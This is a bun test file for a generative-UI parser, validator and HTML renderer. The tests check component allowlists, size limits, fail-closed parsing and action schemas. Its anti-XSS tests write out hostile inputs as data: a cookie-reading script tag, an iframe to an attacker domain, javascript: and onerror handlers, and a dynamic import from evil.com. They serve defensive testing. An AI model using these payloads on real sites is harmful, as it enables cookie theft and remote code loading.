import { describe, expect, it } from 'bun:test';
import {
  OpenUiParser,
  validateOpenUiNode,
  createUIActionEvent,
  UIActionPayloadSchema,
  GENERATIVE_UI_LIMITS,
  renderOpenUiToHtml,
  sanitizeText,
  containsMaliciousContent,
  OpenUiNode,
} from '../src';

describe('Generative UI - Safe AST Validation & Component Schemas', () => {
  it('validates a complete tree of allowlisted components', () => {
    const validTree: OpenUiNode = {
      type: 'Stack',
      props: { direction: 'vertical', gap: 'md', align: 'stretch', justify: 'start' },
      children: [
        {
          type: 'Metric',
          props: {
            label: 'Total Memory Chunks',
            value: 1250,
            unit: 'chunks',
            change: { value: '+12%', direction: 'up' },
            description: 'Weekly growth in stored semantic records',
          },
        },
        {
          type: 'Badge',
          props: { label: 'GROUNDED', variant: 'accent' },
        },
        {
          type: 'EvidenceList',
          props: {
            title: 'Verified Evidence',
            items: [
              {
                id: 'ev_1',
                text: 'The architecture guarantees immutable blob storage in R2.',
                source: 'ADR-0001',
                confidence: 0.98,
                verified: true,
              },
            ],
          },
        },
        {
          type: 'Citation',
          props: {
            chunkId: 'chk_123',
            index: 1,
            quote: 'Neon is canonical for business state.',
            sourceTitle: 'ADR-0001',
            verified: true,
          },
        },
        {
          type: 'Table',
          props: {
            caption: 'Model Latency Benchmarks',
            columns: [
              { key: 'model', header: 'Model', align: 'left' },
              { key: 'latency', header: 'Latency (ms)', align: 'right' },
            ],
            rows: [
              { model: 'Gemini 2.5 Flash', latency: 240 },
              { model: 'Claude 3.7 Sonnet', latency: 450 },
            ],
          },
        },
        {
          type: 'Timeline',
          props: {
            title: 'Project Milestones',
            events: [
              {
                id: 'ev_launch',
                date: '2026-10-01',
                title: 'Phase 1 MVP',
                description: 'Initial deployment to production.',
                status: 'completed',
              },
            ],
          },
        },
        {
          type: 'Chart',
          props: {
            type: 'bar',
            title: 'Memory Index Distribution',
            data: [
              { label: 'Workspaces', value: 45 },
              { label: 'Journals', value: 120 },
            ],
          },
        },
        {
          type: 'Progress',
          props: { value: 75, label: 'Sync in progress', status: 'active' },
        },
        {
          type: 'ConfirmAction',
          props: {
            actionId: 'confirm_export',
            title: 'Confirm GDPR Export',
            description: 'You are about to export all personal memories.',
            confirmLabel: 'Export Now',
            isDestructive: false,
          },
        },
        {
          type: 'EmptyState',
          props: {
            title: 'No Memories Found',
            description: 'Try adjusting your search query or uploading notes.',
            actionLabel: 'Add Note',
          },
        },
      ],
    };

    const result = validateOpenUiNode(validTree);
    expect(result.valid).toBe(true);
    if (result.valid) {
      expect(result.node.type).toBe('Stack');
      expect(result.node.children?.length).toBe(10);
    }
  });

  it('rejects unknown or disallowed component names', () => {
    const maliciousNode = {
      type: 'RawHtmlScriptInjection',
      props: { script: 'alert("xss")' },
    };

    const result = validateOpenUiNode(maliciousNode);
    expect(result.valid).toBe(false);
    if (!result.valid) {
      expect(result.error).toContain('Unknown or disallowed component type');
    }
  });

  it('enforces maximum text length (1,000 characters)', () => {
    const overlongText = 'a'.repeat(1_001);
    const node = {
      type: 'Text',
      props: { content: overlongText },
    };

    const result = validateOpenUiNode(node);
    expect(result.valid).toBe(false);
    if (!result.valid) {
      expect(result.error).toContain('cannot exceed 1000 characters');
    }
  });

  it('enforces maximum nesting depth limit of 5', () => {
    // Construct tree with depth 6
    const level6: OpenUiNode = { type: 'Text', props: { content: 'Level 6' } };
    const level5: OpenUiNode = { type: 'Stack', props: { direction: 'vertical' }, children: [level6] };
    const level4: OpenUiNode = { type: 'Stack', props: { direction: 'vertical' }, children: [level5] };
    const level3: OpenUiNode = { type: 'Stack', props: { direction: 'vertical' }, children: [level4] };
    const level2: OpenUiNode = { type: 'Stack', props: { direction: 'vertical' }, children: [level3] };
    const level1: OpenUiNode = { type: 'Stack', props: { direction: 'vertical' }, children: [level2] };

    const result = validateOpenUiNode(level1);
    expect(result.valid).toBe(false);
    if (!result.valid) {
      expect(result.error).toContain('Exceeded maximum nesting depth of 5');
    }
  });

  it('enforces table limits: max 6 columns and max 20 rows', () => {
    // 7 columns (exceeds max 6)
    const tooManyCols = {
      type: 'Table',
      props: {
        columns: Array.from({ length: 7 }, (_, i) => ({ key: `col_${i}`, header: `Col ${i}` })),
        rows: [{ col_0: 'val' }],
      },
    };

    const colResult = validateOpenUiNode(tooManyCols);
    expect(colResult.valid).toBe(false);
    if (!colResult.valid) {
      expect(colResult.error).toContain('Columns cannot exceed 6');
    }

    // 21 rows (exceeds max 20)
    const tooManyRows = {
      type: 'Table',
      props: {
        columns: [{ key: 'c1', header: 'H1' }],
        rows: Array.from({ length: 21 }, (_, i) => ({ c1: `row_${i}` })),
      },
    };

    const rowResult = validateOpenUiNode(tooManyRows);
    expect(rowResult.valid).toBe(false);
    if (!rowResult.valid) {
      expect(rowResult.error).toContain('Rows cannot exceed 20');
    }
  });

  it('enforces chart limit of max 50 points', () => {
    const tooManyPoints = {
      type: 'Chart',
      props: {
        type: 'bar',
        data: Array.from({ length: 51 }, (_, i) => ({ label: `pt_${i}`, value: i })),
      },
    };

    const result = validateOpenUiNode(tooManyPoints);
    expect(result.valid).toBe(false);
    if (!result.valid) {
      expect(result.error).toContain('cannot exceed 50 points');
    }
  });

  it('enforces max array items limit (20 items)', () => {
    const tooManyItems = {
      type: 'EvidenceList',
      props: {
        items: Array.from({ length: 21 }, (_, i) => ({
          id: `item_${i}`,
          text: `Evidence item ${i}`,
        })),
      },
    };

    const result = validateOpenUiNode(tooManyItems);
    expect(result.valid).toBe(false);
    if (!result.valid) {
      expect(result.error).toContain('cannot exceed 20');
    }
  });
});

describe('Generative UI - Security, Sanitization & Anti-XSS', () => {
  it('detects and rejects script tag injections', () => {
    const malicious = '<script>alert(document.cookie)</script>';
    expect(containsMaliciousContent(malicious)).toBe(true);
    expect(OpenUiParser.containsDangerousContent(malicious)).toBe(true);

    const parseResult = OpenUiParser.parse(malicious);
    expect(parseResult.ok).toBe(false);
    expect(parseResult.ast).toBeNull();
    expect(parseResult.sanitizedMarkdown).not.toContain('<script>');
  });

  it('detects and rejects iframe tag injections', () => {
    const malicious = '<iframe src="https://evil.attacker.com"></iframe>';
    expect(containsMaliciousContent(malicious)).toBe(true);

    const parseResult = OpenUiParser.parse(malicious);
    expect(parseResult.ok).toBe(false);
    expect(parseResult.ast).toBeNull();
  });

  it('detects and rejects javascript: protocol and event handlers', () => {
    const jsUri = 'javascript:stealCredentials()';
    const inlineHandler = '<img src="x" onerror="stealData()">';

    expect(containsMaliciousContent(jsUri)).toBe(true);
    expect(containsMaliciousContent(inlineHandler)).toBe(true);

    const cleanedJs = sanitizeText(jsUri);
    expect(cleanedJs).not.toContain('javascript:');

    const cleanedHandler = sanitizeText(inlineHandler);
    expect(cleanedHandler).not.toContain('onerror=');
  });

  it('detects dynamic import and eval attempts', () => {
    const dynamicCode = 'import("https://evil.com/payload.js")';
    const evalCode = 'eval("maliciousCode()")';

    expect(OpenUiParser.containsDangerousContent(dynamicCode)).toBe(true);
    expect(OpenUiParser.containsDangerousContent(evalCode)).toBe(true);

    const result = OpenUiParser.parse(`\`\`\`openui\n${dynamicCode}\n\`\`\``);
    expect(result.ok).toBe(false);
    expect(result.ast).toBeNull();
  });

  it('rejects inline style attributes to preserve design tokens', () => {
    const inlineStyled = '<div style="background: red; position: fixed;">Deceptive UI</div>';
    expect(OpenUiParser.containsDangerousContent(inlineStyled)).toBe(true);
  });
});

describe('OpenUiParser - Parsing & Fail-Closed Robustness', () => {
  it('parses valid fenced codeblock ```openui ... ```', () => {
    const response = `Here is your summary:
\`\`\`openui
{
  "type": "Metric",
  "props": {
    "label": "Grounded Recall",
    "value": "99.8%",
    "unit": "pct",
    "change": { "value": "+2.1%", "direction": "up" }
  }
}
\`\`\`
Let me know if you want more details.`;

    const result = OpenUiParser.parse(response);
    expect(result.ok).toBe(true);
    expect(result.isGenerativeUi).toBe(true);
    expect(result.ast?.type).toBe('Metric');
    expect((result.ast?.props as any).label).toBe('Grounded Recall');
    expect(result.sanitizedMarkdown).toContain('Here is your summary:');
    expect(result.sanitizedMarkdown).toContain('Let me know if you want more details.');
  });

  it('parses OpenUI Lang bracketed syntax', () => {
    const langInput = `Stack (direction: "vertical", gap: "md") {
  Metric (label: "Active Workspaces", value: 4)
  Badge (label: "VERIFIED", variant: "accent")
}`;

    const result = OpenUiParser.parse(langInput);
    expect(result.ok).toBe(true);
    expect(result.ast?.type).toBe('Stack');
    expect(result.ast?.children?.length).toBe(2);
    expect(result.ast?.children?.[0]?.type).toBe('Metric');
    expect(result.ast?.children?.[1]?.type).toBe('Badge');
  });

  it('parses self-closing and nested XML/JSX syntax', () => {
    const xmlInput = '<Metric label="Verified Sources" value="12" />';
    const result = OpenUiParser.parse(xmlInput);
    expect(result.ok).toBe(true);
    expect(result.ast?.type).toBe('Metric');
    expect((result.ast?.props as any).label).toBe('Verified Sources');
  });

  it('fails closed safely on malformed JSON inside openui block', () => {
    const broken = `\`\`\`openui
{
  "type": "Metric",
  "props": { "label": "Broken", "value": 100,
\`\`\``;

    const result = OpenUiParser.parse(broken);
    expect(result.ok).toBe(false);
    expect(result.ast).toBeNull();
    // Provides safe fallback
    expect(result.sanitizedMarkdown).toBeDefined();
    expect(result.error).toBeDefined();
  });

  it('returns clean markdown when given standard text without openui', () => {
    const plain = 'This is a standard text response explaining how vector search works in Debo.';
    const result = OpenUiParser.parse(plain);
    expect(result.ok).toBe(true);
    expect(result.ast).toBeNull();
    expect(result.isGenerativeUi).toBe(false);
    expect(result.sanitizedMarkdown).toBe(plain);
  });

  it('handles streaming chunks progressively without throwing', () => {
    const partialStream = `Streaming thoughts...\n\`\`\`openui\n{"type": "Metric", "props": {"label": "Progress"`;
    const result = OpenUiParser.parseStream(partialStream);
    expect(result.ok).toBe(true);
    expect(result.isGenerativeUi).toBe(true);
    expect(result.ast).toBeNull();
    expect(result.sanitizedMarkdown).toBeDefined();
  });
});

describe('Generative UI - Action Event Dispatch & Schema Validation', () => {
  it('creates and validates valid UIActionEvents', () => {
    const event = createUIActionEvent({
      actionId: 'act_filter_memories',
      name: 'filter_memories',
      payload: { query: 'cryptography', tag: 'security' },
    });

    expect(event.actionId).toBe('act_filter_memories');
    expect(event.name).toBe('filter_memories');
    expect(event.payload).toEqual({ query: 'cryptography', tag: 'security' });
    expect(event.isDestructive).toBe(false);
    expect(event.timestamp).toBeDefined();

    const parsed = UIActionPayloadSchema.safeParse(event);
    expect(parsed.success).toBe(true);
  });

  it('validates destructive action events with approval token', () => {
    const event = createUIActionEvent({
      actionId: 'act_purge_workspace',
      name: 'purge_workspace',
      payload: { workspaceId: 'ws_demo' },
      isDestructive: true,
      approvalToken: 'appr_valid_token_xyz123',
    });

    expect(event.isDestructive).toBe(true);
    expect(event.approvalToken).toBe('appr_valid_token_xyz123');

    const parsed = UIActionPayloadSchema.safeParse(event);
    expect(parsed.success).toBe(true);
  });

  it('rejects action events with invalid actionId characters or malicious names', () => {
    const badId = {
      actionId: 'act/with/slashes',
      name: 'filter',
      payload: {},
      timestamp: new Date().toISOString(),
      isDestructive: false,
    };
    expect(UIActionPayloadSchema.safeParse(badId).success).toBe(false);

    const xssName = {
      actionId: 'act_valid',
      name: '<script>alert(1)</script>',
      payload: {},
      timestamp: new Date().toISOString(),
      isDestructive: false,
    };
    expect(UIActionPayloadSchema.safeParse(xssName).success).toBe(false);
  });
});

describe('Generative UI - HTML String Renderer', () => {
  it('renders an allowlisted component AST tree into sanitized HTML', () => {
    const tree: OpenUiNode = {
      type: 'Stack',
      props: { direction: 'vertical' },
      children: [
        {
          type: 'Metric',
          props: { label: 'Audit Score', value: '100%' },
        },
        {
          type: 'Text',
          props: { content: 'All checks passed cleanly.' },
        },
      ],
    };

    const html = renderOpenUiToHtml(tree);
    expect(html).toContain('debo-openui-stack');
    expect(html).toContain('Audit Score');
    expect(html).toContain('100%');
    expect(html).toContain('All checks passed cleanly.');
  });
});
